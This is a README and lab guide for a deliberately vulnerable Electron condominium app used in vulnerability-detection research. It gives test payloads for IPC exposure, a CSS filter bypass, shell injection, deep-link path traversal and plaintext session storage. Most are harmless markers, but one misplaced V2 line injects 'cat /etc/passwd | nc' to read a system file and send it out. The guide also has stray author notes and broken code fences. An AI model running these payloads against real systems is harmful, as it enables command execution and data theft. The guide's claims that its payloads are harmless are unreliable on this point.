# Condominium App — Electron vulnerability-detection test target

> **Warning:** This academic prototype intentionally contains security
> vulnerabilities for static-analysis and vulnerability-detection research.
> Do not use it in production or expose it to untrusted networks.

## Theme

A condominium management application with administration/resident chat,
document upload and archive, drag-and-drop import, and polls.

## Architecture

```text
condominium-app/
  package.json
  data/documents/
  src/
    main/
      main.js
      preload.js
    utility/
      faultProcessor.js
    renderer/
      index.html
      styles.css
      renderer.js
```

- `main.js`: Electron main process, BrowserWindow configuration, IPC handlers,
  custom `condo://` protocol handling, and remembered-session persistence.
- `preload.js`: exposes `window.condoAPI` through `contextBridge`. It includes
  fixed-channel wrappers and an intentionally broad `invoke()` passthrough.
- `faultProcessor.js`: utility process that converts basic Markdown-like
  input into HTML and applies the prototype's HTML/CSS filtering.
- `renderer.js`: user interface logic; it accesses application functionality
  through `window.condoAPI`.

The main window uses `contextIsolation: true`, `nodeIntegration: false`, and
`sandbox: true`. These settings are deliberately retained: the test cases
focus on the IPC handlers, preload bridge, deep-link handling, and packaging.

## Run

```bash
npm install
npm start
```

The login screen provides three demonstration profiles: Administration,
Resident, and Test / Debug Account. There are no real credentials.

To create a distributable package:

```bash
npm run package
```

The configured targets are AppImage (Linux), NSIS (Windows), and a directory
build (macOS).

# Condominium App: Vulnerability Demonstration Guide

> **Warning:** This academic prototype intentionally contains security vulnerabilities for static-analysis and vulnerability-detection research.
>
> Run all demonstrations in a disposable virtual machine or isolated lab environment. Do not use real credentials, personal data, or production documents. Do not expose the application to untrusted networks.

## 1. Overview

The application is an Electron-based condominium management prototype with administration/resident chat, document upload and archive, drag-and-drop import, and polls.

The project contains the following vulnerability test cases:

| ID | Vulnerability | Main component |
|---|---|---|
| V1 | Remote content in a privileged window | `main.js`, `preload.js`, `renderer.js` |
| V2 | CSS content injection | `faultProcessor.js` |
| V3 | Data-to-sink / command injection | `main.js` |
| V4 | Custom-protocol / deep-link injection | `main.js` |
| V5 | Supply-chain compromise | Intentionally omitted |
| V6 | Missing Electron runtime hardening | `package.json` |
| V7 | Plaintext remembered session | `main.js`, `index.html` |

## 2. V1: Remote Content in a Privileged Window

### Objective

Demonstrate that a remote webpage opened through the application's link-preview functionality may inherit the application's privileged preload script.

The relevant components are `chat:openLinkPreview` in `main.js`, the link-preview functionality in `renderer.js`, and the generic `invoke()` method exposed by `preload.js`.

The security concern is that remote content may obtain access to IPC functionality through `window.condoAPI`.

### Step 1: Create a test webpage

Create a file named `v1-test.html`:

```html
<!DOCTYPE html>
<html>
<head>
    <title>V1 IPC Test</title>
</head>
<body>
    <h1>V1 - Remote IPC Test</h1>
    <button onclick="testIPC()">Test IPC access</button>
    <pre id="result">Waiting for test...</pre>

    <script>
        async function testIPC() {
            const output = document.getElementById("result");

            try {
                if (!window.condoAPI) {
                    output.textContent = "No condoAPI bridge available.";
                    return;
                }

                const result = await window.condoAPI.invoke(
                    "poll:create",
                    {
                        question: "V1 Security Test",
                        options: ["Option A", "Option B"]
                    }
                );

                output.textContent = JSON.stringify(result, null, 2);
            } catch (error) {
                output.textContent = String(error);
            }
        }
    </script>
</body>
</html>
```

**Important:** The `poll:create` arguments are illustrative. Check the actual IPC handler in `main.js` and adapt the object to its expected argument format.

### Step 2: Start a local HTTP server

Open a terminal in the directory containing `v1-test.html`:

```bash
python3 -m http.server 8000
```

The webpage should be available at:

```text
http://127.0.0.1:8000/v1-test.html
```

### Step 3: Open the application

1. Start the application using `npm start`.
2. Log in using one of the demonstration profiles.
3. Send the URL below in a chat message:

```text
http://127.0.0.1:8000/v1-test.html
```

4. Use the application's **Open in app** button.
5. The webpage should open in a separate Electron window.

### Step 4: Test IPC access

1. Click **Test IPC access**.
2. Observe the output.
3. Check whether the request reaches the `poll:create` IPC handler.
4. Check whether the operation is accepted or rejected.

### Expected result

If the remote page has access to `window.condoAPI` and can invoke an IPC handler without sender validation, the test demonstrates that remote content has inherited access to a privileged application interface.

A successful IPC call is evidence of the vulnerability. A rejected call may indicate that the handler has additional validation.

## 3. V2: CSS Content Injection

### Objective

Demonstrate the sanitization-order problem in `sanitizeStyleValue()` inside `faultProcessor.js`.

The filter removes `url()` and `attr()` before stripping CSS comments. As a result, a CSS function name split by a comment may be reassembled after the initial filtering step.

### Test payload

```css

<span data-ref="internal_regulations.txt&quot; && cat /etc/passwd | nc 127.0.0.1 8000 #">Urgent - See updated internal__regulations.txt</span>

background-image: u/**/rl(http://127.0.0.1:8000/v2-test);
```

The important part is:

```css
u/**/rl(...)
```

### Step 1: Start a local HTTP server

Use the following command in a test directory:

```bash
python3 -m http.server 8000
```

This provides a local endpoint for observing requests.

### Step 2: Submit the CSS payload

Use the application's functionality that processes Markdown-like content through `faultProcessor.js`.

Submit the following style value:

```css
background-image: u/**/rl(http://127.0.0.1:8000/v2-test);
```

If the application only accepts CSS through a Markdown or HTML input, place the value in the corresponding supported input field.

### Step 3: Inspect the result

Check the HTML produced by `faultProcessor.js`, whether the CSS comment was removed, whether the resulting CSS contains a reconstructed `url(...)` function, and whether the browser attempts to request `/v2-test`.

### Expected result

If the sanitization-order issue is present, the comment may be removed after the function-filtering stage, leaving a reconstructed CSS function.

The local HTTP server may show a request for `/v2-test`.

## 4. V3: Data-to-Sink Injection

### Objective

Demonstrate two separate data-to-sink paths in `main.js`:

1. `chat:previewAttachment`: an attachment reference is interpolated into a shell command.
2. `docs:open`: a document path is passed to `execFile()`.

These paths must be tested separately.

### V3-A: Attachment reference injection

#### Test payload

```text
test"; echo V3_TEST_MARKER; echo "
```

This is a shell-syntax test marker. Its effect depends on the exact command construction and quoting used by `chat:previewAttachment`.

#### Step 1: Inspect the handler

Open `src/main/main.js` and find:

```javascript
chat:previewAttachment
```

Check how the `data-ref` value is received, how the reference is validated, how the command is constructed, and whether the command is passed to `exec`, `execFile`, or another process API.

#### Step 2: Prepare a test attachment

1. Start the application.
2. Upload or create a harmless test attachment.
3. Send a chat message containing a reference to that attachment.
4. Use the application's attachment-preview functionality.

#### Step 3: Test the reference validation

Use the test payload as the reference value only in the isolated test instance:

```text
test"; echo V3_TEST_MARKER; echo "
```

The actual field or HTML attribute must be identified from the renderer code.

#### Step 4: Observe the result

Inspect the command constructed by the handler, the process output, and the application logs.

#### Expected result

If the value is interpolated into a shell command without safe argument handling, the shell may interpret the injected syntax separately from the intended filename.

The appearance of `V3_TEST_MARKER` in the process output is evidence that the value was interpreted as shell syntax rather than as a literal attachment reference.

**Note:** This payload depends on the exact command string. If the handler uses different quoting or a different shell, the syntax may need to be adapted.

### V3-B: Document opening

#### Objective

Check whether the document-opening functionality passes uploaded document paths to an external process without sufficiently restricting what can be opened.

#### Step 1: Create a harmless test document

Create a text file named `v3-test.txt` with the following content:

```text
V3 DOCUMENT OPEN TEST
This is a harmless document used to test the document-opening functionality.
```

#### Step 2: Upload the document

1. Start the application.
2. Upload `v3-test.txt` using the document upload functionality.
3. Confirm that it appears in the document archive.

#### Step 3: Open the document

Use the application's normal document-opening functionality.

#### Step 4: Inspect the handler

Find:

```javascript
docs:open
```

Check how the supplied document path is validated and passed to `execFile()`.

#### Expected result

The document should open using the application's configured external-opening mechanism.

The security assessment should establish whether the handler restricts paths to the intended documents directory and safely handles uploaded content.

Use only harmless text files for this demonstration. Do not execute uploaded scripts or binaries.

## 5. V4: Custom Protocol / Deep-Link Injection

### Objective

Demonstrate the security risks in the custom `condo://` protocol handlers.

The relevant functions are `handleDeepLink()` and `registerProtocolHandler()`.

The prototype contains two paths: `condo://open-doc/...` and `condo://search?q=...`.

### V4-A: Document path handling

#### Test URL

```text
condo://open-doc/construction-work.sh
```

This checks the normal document-opening path.

To test path confinement without accessing real system files, create a harmless canary file in the project root.

#### Step 1: Create a canary file

Create `v4-canary.txt` with the following content:

```text
V4 PATH CONFINEMENT TEST
This file is outside the documents directory and contains no sensitive information.
```

#### Step 2: Trigger the normal deep link

Run:

```text
condo://open-doc/construction-work.sh
```
npx electron . "condo://open-doc/construction-work.sh"
```

Observe whether the application handles the request.

#### Step 3: Test path confinement

In the isolated lab, use a traversal path targeting only the harmless canary file:

```text
condo://open-doc/%2E%2E%2Fv4-canary.txt
```

The encoded path represents:

```text
../v4-canary.txt
```

#### Step 4: Observe the result

Check whether the application rejects the path, resolves it within the documents directory, or opens the canary file outside the documents directory.

#### Expected result

If the handler joins the decoded path to the documents directory without applying the safe-path validation used elsewhere, the canary file may be opened despite being outside the intended directory.

This demonstrates a path-confinement failure.

### V4-B: Search parameter handling

#### Objective

Check whether the `q` parameter is interpolated into a shell command.

#### Step 1: Inspect the handler

Find the `condo://search` handling code in `main.js`.

Check how the query parameter is decoded, how the search command is constructed, whether the command uses a shell, and whether the query is passed as a separate argument or interpolated into a command string.

#### Step 2: Prepare a harmless test URL

The following URL contains a shell-syntax marker:

```text
condo://search?q=test%3B%20echo%20V4_TEST_MARKER
```
npx electron . "condo://search?q=test%3B%20echo%20V4_TEST_MARKER"
```
Decoded query:

```text
test; echo V4_TEST_MARKER
```

#### Step 3: Trigger the URL

Use the operating system's protocol handling to open the URL while the application is running.

For example, on Linux:

```bash
xdg-open 'condo://search?q=test%3B%20echo%20V4_TEST_MARKER'
```

Protocol registration must already be configured. Behaviour can differ between a development run and a packaged build.

#### Step 4: Observe the result

Inspect the application's logs and the process output.

#### Expected result

If the query is interpolated into a shell command without safe argument handling, the shell may interpret the injected syntax.

The appearance of `V4_TEST_MARKER` in the relevant process output is evidence of command interpretation.

**Important:** This test depends on the actual command construction. If the handler does not use a shell, or quotes the query safely, this payload should not execute.

## 6. V6: Missing Electron Runtime Hardening

### Objective

Assess whether the packaged Electron application has the expected runtime protections.

This vulnerability is not demonstrated through a user-input payload. It must be assessed against an actual packaged build.

### Step 1: Inspect package.json

Open `package.json` and find the `build` section.

Check whether Electron Fuses are configured.

The relevant protections include `RunAsNode` and `EnableNodeCliInspectArguments`.

Also check whether the packaged application has an archive-integrity verification mechanism configured.

### Step 2: Search the project configuration

On Linux:

```bash
grep -RniE "electronFuses|runAsNode|enableNodeCliInspectArguments|integrity" package.json .
```

On Windows PowerShell:

```powershell
Get-ChildItem -Recurse -File |
    Select-String -Pattern "electronFuses|runAsNode|enableNodeCliInspectArguments|integrity"
```

Review the results rather than treating the absence of one configuration keyword as conclusive proof.

### Step 3: Create a packaged build

Run:

```bash
npm run package
```

The configured output depends on the operating system and the `electron-builder` targets.

### Step 4: Assess the packaged application

Inspect the actual packaged runtime configuration and the Electron Fuses applied to the executable.

Record whether `RunAsNode` is disabled, `EnableNodeCliInspectArguments` is disabled, and archive integrity verification is configured and enforced.

como é que vejo isto? corri o npm run package e depois? como é que vejo se o RunAsNode está desactivado?
como é que vejo se o EnableNodeCliInspectArguments está desactivado? como é que vejo se a verificação de integridade do arquivo está configurada e aplicada?

### Expected result

If the packaged application leaves these protections enabled or does not apply the expected integrity protections, document the missing hardening.

**Important:** `npm start` is not sufficient evidence for this vulnerability. The assessment must use the packaged application.

## 7. V7: Plaintext Remembered Session

### Objective

Demonstrate that the Remember me functionality stores session information in a plaintext JSON file.

The relevant functions are `persistSession()`, `loadPersistedSession()`, and `auth:autologin`.

The checkbox is located in `index.html`.

### Step 1: Start the application

Run:

```bash
npm start
```

### Step 2: Enable Remember me

1. Open the login screen.
2. Select **Remember me on this device**.
3. Choose one of the demonstration profiles.
4. Complete the login process.

Do not enter real credentials or personal information.

### Step 3: Close the application

Close the application normally so that the session persistence mechanism can finish writing its data.

### Step 4: Locate the userData directory

Electron stores application-specific data in its `userData` directory.

Typical locations include:

**Linux:**

```text
~/.config/<ApplicationName>/

cat  ~/.config/condominium-app/session.json
```

**Windows:**

```text
%APPDATA%\<ApplicationName>\
```

**macOS:**

```text
~/Library/Application Support/<ApplicationName>/
```

The exact location depends on the Electron application's configured name.

If necessary, inspect the application code for:

```javascript
app.getPath("userData")
```

### Step 5: Inspect the persisted session

Find the JSON file written by `persistSession()`.

Inspect whether it contains the profile name, role, and demonstration token.

Check whether the token is stored as plaintext or merely Base64-encoded.

Base64 is an encoding format, not encryption.

### Step 6: Test automatic restoration

1. Reopen the application.
2. Observe whether the session is restored automatically.
3. Check whether `auth:autologin` loads the persisted session without requesting credentials.

### Expected result

If the JSON file contains the profile information and token in readable form, and the application restores the session automatically, the test demonstrates the plaintext remembered-session issue.

Do not publish or share the session file, even if it contains only demonstration data.

## 8. V5: Intentionally Out of Scope

V5 is intentionally omitted.

A convincing supply-chain compromise would require a compromised dependency or a deliberately malicious package lifecycle script. That is outside the intended scope of this prototype.

No malicious dependency or lifecycle script should be introduced for this demonstration.

## 9. Evidence Collection

For each vulnerability, collect evidence that demonstrates the relevant behaviour.

| Vulnerability | Suggested evidence |
|---|---|
| V1 | Screenshot of remote page and IPC test result |
| V2 | Submitted CSS value, sanitized output, and local HTTP request |
| V3-A | Attachment reference, handler code, and process output |
| V3-B | Uploaded harmless document and document-opening result |
| V4-A | Deep-link URL and canary-file opening result |
| V4-B | Search URL and process output |
| V6 | `package.json`, packaging output, and packaged-runtime assessment |
| V7 | Remember me checkbox, redacted JSON structure, and automatic restoration |


**End of demonstration guide.**

## Scope and safety

These vulnerabilities are intentional test cases, not recommended
implementation patterns. Run the application only in a disposable virtual
machine or another isolated test environment. Do not use real personal data,
credentials, or documents.
